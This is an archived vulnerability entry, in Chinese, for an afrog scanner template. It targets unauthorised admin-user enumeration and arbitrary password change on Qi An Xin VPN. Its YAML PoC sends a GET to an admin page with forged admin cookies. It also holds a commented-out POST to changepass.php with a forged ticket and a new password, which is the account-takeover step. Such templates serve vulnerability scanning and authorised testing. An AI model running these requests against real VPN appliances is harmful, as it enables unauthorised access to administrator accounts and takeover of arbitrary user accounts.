---
title: 'qianxin-userlist-motify-user-password: 奇安信 VPN 未授权管理用户遍历及任意账号密码修改'
cve: ''
severity: 高危
type: ''
vendor: 奇安信
product: 奇安信VPN
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/qianxin-userlist-motify-user-password.yaml
biupoc_url: https://poc.biu.life/ti/-ipGQecy5N8C0qz__zg2r-eOLYSEPp6bAONlgMV51DIdfUE9FBxGPE5kqWOauiEVqA0Ei0EvHZYoHOolHbckSY7ySqhWOV9Xj77T3mCglrV8wvBqqcDtrUhySFkmC0Qc7IFqS0P2r8w1xHb5zVeXjp5xP_gNqqgqGLJlqutDBnMvetPWvjU
references:
- https://github.com/GuoRong-X/QiAnxin_VPN_POC
- https://stack.chaitin.com/vuldb/detail/64589df2-07b0-46bb-abac-1023c795407d
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E5%A4%A9%E6%93%8E/%E5%A5%87%E5%AE%89%E4%BF%A1VPN%E4%BB%BB%E6%84%8F%E7%94%A8%E6%88%B7%E5%AF%86%E7%A0%81%E9%87%8D%E7%BD%AE.md
- https://cn-sec.com/archives/1864882.html
- https://github.com/adeljck/QAX_VPN_Crack
- https://buaq.net/go-167543.html
- https://cn-sec.com/archives/1957026.html
---

# qianxin-userlist-motify-user-password: 奇安信 VPN 未授权管理用户遍历及任意账号密码修改

> 数据来源：[BiuPoC](https://poc.biu.life/ti/-ipGQecy5N8C0qz__zg2r-eOLYSEPp6bAONlgMV51DIdfUE9FBxGPE5kqWOauiEVqA0Ei0EvHZYoHOolHbckSY7ySqhWOV9Xj77T3mCglrV8wvBqqcDtrUhySFkmC0Qc7IFqS0P2r8w1xHb5zVeXjp5xP_gNqqgqGLJlqutDBnMvetPWvjU) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：奇安信VPN
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

奇安信VPN未授权管理用户遍历及任意账号密码修改

## PoC

```yaml
id: qianxin-userlist-motify-user-password

info:
  name: 奇安信 VPN 未授权管理用户遍历及任意账号密码修改
  author: Zhiliao
  severity: critical
  verified: true
  description: |-
    奇安信VPN未授权管理用户遍历及任意账号密码修改
  reference:
    - https://cn-sec.com/archives/1785824.html
  created: 2023/06/07
  tags: qianxin

set:
  baseurl: request.url
rules:
  r0:
    request:
      method: GET
      path: /admin/group/x_group.php?id=1
      headers:
        Cookie: admin_id=1; gw_admin_ticket=1;
    expression: |
      response.status == 200 && 
      response.body.bcontains(b'group_action.php') && 
      response.body.bcontains(b'anonymous')
  # r1:
  #   request:
  #     method: POST
  #     path: /changepass.php?type=2
  #     headers:
  #       Cookie: admin_id=1; gw_user_ticket=ffffffffffffffffffffffffffffffff; last_step_param={"this_name":"anonymous","subAuthId":"1"}
  #       Origin: "{{baseurl}}"
  #       Referer: "{{baseurl}}/welcome.php"
  #     body: old_pass=&password=a123456&repassword=a123456
expression: r0()
```

独立文件：[`pocs/2025/2025_qianxin-userlist-motify-user-password-奇安信-vpn-未授权管理用户遍历及任意账号密码修改.yaml`](../../pocs/2025/2025_qianxin-userlist-motify-user-password-奇安信-vpn-未授权管理用户遍历及任意账号密码修改.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/qianxin-userlist-motify-user-password.yaml
- https://github.com/GuoRong-X/QiAnxin_VPN_POC
- https://stack.chaitin.com/vuldb/detail/64589df2-07b0-46bb-abac-1023c795407d
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E5%A4%A9%E6%93%8E/%E5%A5%87%E5%AE%89%E4%BF%A1VPN%E4%BB%BB%E6%84%8F%E7%94%A8%E6%88%B7%E5%AF%86%E7%A0%81%E9%87%8D%E7%BD%AE.md
- https://cn-sec.com/archives/1864882.html
- https://github.com/adeljck/QAX_VPN_Crack
- https://buaq.net/go-167543.html
- https://cn-sec.com/archives/1957026.html
